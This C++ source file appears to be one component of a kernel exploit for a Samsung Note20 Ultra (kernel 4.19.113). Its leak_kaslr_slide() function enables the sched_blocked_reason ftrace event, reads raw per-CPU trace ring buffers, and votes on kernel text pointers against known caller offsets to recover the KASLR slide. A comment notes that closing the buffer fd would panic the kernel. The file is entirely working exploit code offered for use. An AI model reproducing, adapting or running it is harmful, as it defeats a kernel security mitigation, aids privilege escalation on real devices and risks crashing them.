#include "kslide.h"
#include <cstdio>
#include <cstdint>
#include <cstring>
#include <unistd.h>
#include <fcntl.h>
#include <cstdlib>
#include <poll.h>

// Note20U 4.19.113-964403：sched_blocked_reason(id=72) 的 caller 只能是
//   worker_thread+0xa0  (offset 0x5f764+0xa0 = 0x5f804)
// 或 wakeup_kswapd+0x18 (offset 0x1d77ec+0x18 = 0x1d7804)
// 两个 offset 均来自目标 vmlinux.elf 符号表。
static const unsigned long TEXT_BASE = 0xffffff8008080000UL;
static const unsigned long CALLER_WORKER = 0x5f804UL;
static const unsigned long CALLER_KSWAPD = 0x1d7804UL;
static const unsigned long SLIDE_GRAN = 0x8000UL;
static const unsigned long SLIDE_MAX = 0x400000UL;

static void wr1(const char *p) {
    int f = open(p, O_WRONLY);
    if (f >= 0) { (void)write(f, "1", 1); close(f); }
}

static void wr0(const char *p) {
    int f = open(p, O_WRONLY);
    if (f >= 0) { (void)write(f, "0", 1); close(f); }
}

// 扫描一段原始 ring buffer，对命中的 text 区指针做已知 offset 判定并投票。
static void scan_buf(const unsigned char *buf, size_t n, unsigned long votes[512]) {
    for (size_t i = 0; i + 8 <= n; i += 4) {
        uint64_t v;
        memcpy(&v, buf + i, 8);
        if (v < 0xffffff8008080000ULL || v >= 0xffffff8010000000ULL) continue;
        unsigned long a = (unsigned long)v - TEXT_BASE - CALLER_WORKER;
        unsigned long b = (unsigned long)v - TEXT_BASE - CALLER_KSWAPD;
        unsigned long cand = 0;
        if (a < SLIDE_MAX && (a & (SLIDE_GRAN - 1)) == 0) cand = a;
        else if (b < SLIDE_MAX && (b & (SLIDE_GRAN - 1)) == 0) cand = b;
        if (cand) {
            unsigned long idx = cand / SLIDE_GRAN;  // slide 以 0x8000 为单位
            if (idx < 512) votes[idx]++;
        }
    }
}

unsigned long leak_kaslr_slide() {
    fprintf(stderr, "[kslide] start\n"); fflush(stderr); fsync(STDERR_FILENO); fsync(STDERR_FILENO);
    wr1("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable");
    fprintf(stderr, "[kslide] enable done\n"); fflush(stderr); fsync(STDERR_FILENO);
    wr1("/sys/kernel/tracing/tracing_on");
    fprintf(stderr, "[kslide] tracing_on done\n"); fflush(stderr); fsync(STDERR_FILENO);
    usleep(5000000);  // 加长积累窗口（worker_thread 只在 workqueue 空闲时阻塞，窗口短可能一次都不阻塞）
    fprintf(stderr, "[kslide] usleep done\n"); fflush(stderr); fsync(STDERR_FILENO);
    wr0("/sys/kernel/tracing/tracing_on");  // 冻结 ring buffer，避免读与记录竞态
    fprintf(stderr, "[kslide] tracing_off done\n"); fflush(stderr); fsync(STDERR_FILENO);

    static unsigned long votes[512];
    memset(votes, 0, sizeof(votes));

    unsigned char *buf = (unsigned char *)malloc(1 << 20);
    if (!buf) return 0;
    fprintf(stderr, "[kslide] malloc done\n"); fflush(stderr); fsync(STDERR_FILENO);

    // 从每个 CPU 的 raw pipe 阻塞读一段并扫描（worker 阻塞事件很多，cpu0 通常就够）。
    int total_scanned = 0;
    for (int cpu = 0; cpu < 8; cpu++) {
        char path[128];
        snprintf(path, sizeof(path), "/sys/kernel/tracing/per_cpu/cpu%d/trace_pipe_raw", cpu);
        int fd = open(path, O_RDONLY);
        fprintf(stderr, "[kslide] cpu%d open fd=%d\n", cpu, fd); fflush(stderr); fsync(STDERR_FILENO);
        if (fd < 0) { fprintf(stderr, "[kslide] cpu%d open fail\n", cpu); continue; }
        struct pollfd pfd = { fd, POLLIN, 0 };
        int pr = poll(&pfd, 1, 2000);
        fprintf(stderr, "[kslide] cpu%d poll=%d\n", cpu, pr); fflush(stderr); fsync(STDERR_FILENO);
        if (pr <= 0) { close(fd); continue; }
        ssize_t n = read(fd, buf, 4096);
        fprintf(stderr, "[kslide] cpu%d read=%zd\n", cpu, n); fflush(stderr); fsync(STDERR_FILENO);
        // close(fd);  // 跳过：tracing_release 消费坏条目会触发内核 panic
        if (n > 0) { scan_buf(buf, (size_t)n, votes); total_scanned += (int)n; }
    }
    fprintf(stderr, "[kslide] total_scanned=%d\n", total_scanned);

    free(buf);

    unsigned long best = 0, bestn = 0;
    for (unsigned long i = 0; i < 512; i++) {
        if (votes[i] > bestn) { bestn = votes[i]; best = i; }
    }
    if (bestn == 0) return 0;
    return best * SLIDE_GRAN;
}
